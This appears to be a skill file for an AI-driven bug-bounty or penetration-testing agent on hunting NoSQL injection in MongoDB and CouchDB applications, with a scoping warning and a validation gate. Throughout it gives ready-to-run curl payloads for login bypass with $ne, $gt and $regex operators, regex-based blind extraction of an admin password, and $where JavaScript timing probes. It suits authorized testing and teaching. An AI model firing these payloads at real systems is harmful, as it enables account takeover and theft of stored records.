---
name: hunt-nosqli
description: 'Hunts NoSQL injection on web applications and APIs backed by MongoDB, CouchDB, or
  similar document stores — any place user input reaches a query without being cast to a plain
  string. Covers MongoDB operator injection ($ne, $gt, $regex, $in, $nin, $where) for
  authentication bypass ({"username":{"$ne":null},"password":{"$ne":null}} and
  {"username":{"$gt":""},"password":{"$gt":""}} log in as the first/admin user), the JSON-body
  vs URL-parameter forms (user[$ne]= array notation), boolean- and time-based blind extraction
  (regex character-by-character, $where with sleep), server-side JavaScript injection via $where,
  and nosqlmap automation. Use when a JSON login/search endpoint accepts username/password or
  filter fields, when Express/Mongoose appears in bundles, when probing whether an operator
  changes the result set, or when extracting data from a blind NoSQL sink. Activates for JSON
  POST auth endpoints, user[$ne]= / [$regex] parameters, MongoDB error strings, and $where
  time-delay probes.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- nosql-injection
- web-application
- mongodb
- operator-injection
- authentication-bypass
- blind-injection
- where-injection
- nosqlmap
- bug-bounty
- ATT&CK-T1190
- OWASP-A03
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1059
owasp:
- A03:2021-Injection
related_skills:
- hunt-sqli
- hunt-auth-bypass
- hunt-rce
---
# Hunt: NoSQL Injection

## When to Use

Use this skill when the target stores data in a document database (MongoDB, CouchDB) and passes
user input into a query. The core flaw: a NoSQL query is a structured object, so if the app lets
the attacker supply an **operator** (`$ne`, `$gt`, `$regex`, `$where`) instead of a plain value,
the attacker rewrites the query logic — bypassing authentication or extracting data.

Every JSON login, search, and filter endpoint is a candidate. Priority targets:

- **JSON authentication** (`/login`, `/api/auth`) accepting `username`/`password` — operator
  injection logs in as the first/admin user without a password.
- **Search / filter** endpoints that build a Mongo query from request fields.
- Stacks fingerprinted as **Express + Mongoose**, **Meteor**, or **CouchDB** (Mango queries).
- Endpoints that accept the **URL-parameter array form** (`user[$ne]=`) — frameworks like
  `qs`/`body-parser` parse `a[b]=c` into a nested object the query trusts.

**Authorization:** only test targets covered by an explicit, written engagement scope. An auth
bypass logs you into a real account and a `$where`/regex extraction reads real records — use
your own test data where possible, keep extraction to a proof sample, and avoid destructive
operators. Confirm the host is in scope before sending payloads.

## Prerequisites

- A proxy (Burp/ZAP) and `curl` to send both JSON bodies and URL-encoded array parameters.
- Ability to switch `Content-Type` (`application/json` vs `application/x-www-form-urlencoded`) —
  the injection shape differs between them.
- An OOB listener only if `$where`/blind paths route to something observable; mostly you rely on
  response differentials and timing.
- `nosqlmap` (optional) for automating blind extraction once a sink is confirmed.

## The Result-Change Gate (read first — non-negotiable)

**A NoSQL error is not a finding. A changed result set — a session you didn't earn, or extracted
data — is.** This is the grounding discipline: a stack trace only proves the input reached the
parser; assert injection only when you change the query's outcome.

**NOT confirmation:**
- A MongoDB error string in the response — proves the input is parsed, not that you control logic.
- A `500` for `{"$ne":null}` — could be a type-check, not exploitable injection.
- A login that fails differently — a status delta alone is a lead, not proof.

**IS confirmation:**
- An **authenticated session/token** returned for a request with no valid password (operator
  bypass).
- A **boolean differential** you control: `$regex: "^a"` vs `$regex: "^z"` returns different
  result counts, letting you read data char-by-char.
- A **reliable time delay** from a `$where` sleep (median over repeats), tying latency to your
  injected JS.

**Workflow:** baseline a normal request → inject an operator → compare result/auth/timing.
Claim NoSQLi only on a changed outcome. An error with an unchanged result set ⇒ no finding.

## Workflow

### Step 1 — Identify the sink and its content type
Find JSON auth/search endpoints. Capture a baseline valid and invalid request so you know the
"success" and "failure" shapes (status, length, redirect, token). Note whether the body is JSON
or form-encoded — it dictates payload form.

### Step 2 — Authentication bypass via operator injection (JSON body)
Replace the password (and/or username) value with an operator object:
```bash
TARGET=https://target.com
# $ne null — match any non-null password
curl -s "$TARGET/api/login" -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":{"$ne":null}}'
# $gt "" — first user in the collection (often admin), no creds needed
curl -s "$TARGET/api/login" -H 'Content-Type: application/json' \
  -d '{"username":{"$gt":""},"password":{"$gt":""}}'
# $regex — match-all
curl -s "$TARGET/api/login" -H 'Content-Type: application/json' \
  -d '{"username":{"$regex":".*"},"password":{"$regex":".*"}}'
# Target a known user with any password
curl -s "$TARGET/api/login" -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":{"$ne":"wrong"}}'
```
Confirmation: a valid session/token comes back. That satisfies the Result-Change Gate.

### Step 3 — URL-parameter / form array notation
When the endpoint is form-encoded, the same operators inject via bracket notation (body-parser /
qs build the nested object for you):
```bash
curl -s "$TARGET/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'username[$gt]=' --data-urlencode 'password[$gt]='
# or in the query string:
curl -s "$TARGET/search?title[\$regex]=.*"
```

### Step 4 — Boolean-blind data extraction
When you can't read data directly but a true/false condition changes the response, use `$regex`
to read a field character by character (anchor with `^`, walk the alphabet):
```bash
# does the admin password start with 'a'? compare response to the baseline
curl -s "$TARGET/api/login" -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":{"$regex":"^a"}}'
# extend the known prefix:  ^s  ^se  ^sec ...
```
A different result for `^a` vs `^z` is the controllable differential — script the walk over
`[a-z0-9]` extending the matched prefix.

### Step 5 — Server-side JavaScript via $where (time-based)
If the backend evaluates `$where` (server-side JS), confirm with a timing oracle and extract
blind:
```bash
# time probe — sleeps ~5s if $where executes
curl -s "$TARGET/search" -H 'Content-Type: application/json' \
  -d '{"$where":"function(){ var d=Date.now(); while(Date.now()-d<5000){} return true; }"}'
# conditional sleep leaks a fact (true branch is slow)
curl -s "$TARGET/search" -H 'Content-Type: application/json' \
  -d '{"$where":"this.password.match(/^a/) && (function(){var d=Date.now();while(Date.now()-d<3000){}return true})()"}'
```
Run each probe 3× and take the median — confirm the slow path tracks your condition, not jitter.

### Step 6 — Automate once the sink is confirmed
```bash
nosqlmap   # interactive: point at the endpoint/param, select Mongo, run blind extraction
```
Only automate after a manual differential proves the sink — automation against a non-injectable
endpoint just produces noise.

## Payload / Bypass Reference

```
# Auth bypass (JSON)   {"username":{"$ne":null},"password":{"$ne":null}}
#                      {"username":{"$gt":""},"password":{"$gt":""}}       ← first/admin user
#                      {"username":{"$regex":".*"},"password":{"$regex":".*"}}
#                      {"username":"admin","password":{"$ne":"wrong"}}
# Auth bypass (form)   username[$gt]=&password[$gt]=    username[$ne]=x&password[$ne]=x
# Blind read (regex)   {"username":"admin","password":{"$regex":"^a"}}  ← walk the prefix
# $where time oracle   {"$where":"function(){var d=Date.now();while(Date.now()-d<5000){}return true;}"}
# $in / $nin           {"role":{"$in":["admin","superadmin"]}}
# Operators            $ne  $gt  $gte  $lt  $regex  $in  $nin  $where  $exists
```

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a guess:

1. **What can the attacker do now?** Show a changed outcome: an authenticated session with no
   valid password, a controllable boolean/time differential, or extracted record data. A MongoDB
   error alone is not impact.
2. **What does the victim lose?** Admin account takeover via auth bypass? Full user-collection
   read via blind extraction? RCE if `$where`/server-side JS reaches dangerous APIs? Quantify
   what data/accounts are reachable.
3. **Reproducible in 10 minutes from scratch?** Endpoint live, the operator still changes the
   result, the differential/timing is reliable (median, not a one-off), and a second person can
   follow the steps.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Operator injection** | Supplying a query operator (`$ne`/`$gt`/`$regex`) where the app expected a scalar value |
| **Auth bypass** | Replacing the password with `{"$ne":null}`/`{"$gt":""}` so the query matches any/first user |
| **Array notation** | Form/query syntax `user[$ne]=x` that body-parser/qs turns into `{user:{$ne:"x"}}` |
| **Boolean blind** | Reading data via a `$regex` condition that flips the response between two states |
| **$where** | MongoDB operator that runs server-side JavaScript — enables time-based blind and sometimes RCE |
| **Result-change** | The proof bar: the query's outcome (auth/data/timing) changes, not just an error |

## Tools & Systems

- **curl / Burp / ZAP** — send JSON bodies and form/array payloads, diff responses
- **nosqlmap** — automated blind extraction after a manual sink is confirmed
- **Express/Mongoose, CouchDB Mango** — the stacks whose query builders are most often injectable

## Common Pitfalls

- **Calling an error "injection."** A MongoDB stack trace proves parsing, not control — require a
  changed result/auth/timing (Result-Change Gate).
- **Wrong payload shape for the content type.** JSON sinks need `{"$ne":...}`; form sinks need
  `user[$ne]=` — sending the wrong one yields a false negative.
- **Ignoring `$gt:""` for the first-user case.** Even without a known username, `$gt:""` on both
  fields often lands on the admin record.
- **Trusting a single slow response.** `$where` timing is jittery — median over repeats and tie
  latency to the injected condition.
- **Automating before confirming.** nosqlmap against a non-injectable endpoint just floods logs;
  prove the differential manually first.

## Related Skills & Chains

- **hunt-sqli** — the same injection mindset for relational backends; methodology (baseline →
  inject → diff → blind-extract) and tooling overlap directly.
- **hunt-auth-bypass** — operator-injection login bypass is a NoSQL path to the broader
  authentication-bypass goal; pair them when the sink is a login.
- **hunt-rce** — `$where`/server-side-JS evaluation can reach dangerous host APIs, turning NoSQLi
  into command execution on some stacks.
- Pairs with Hannibal's recon that fingerprints Express/Mongoose/CouchDB; this skill confirms and
  exploits the document-store query.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
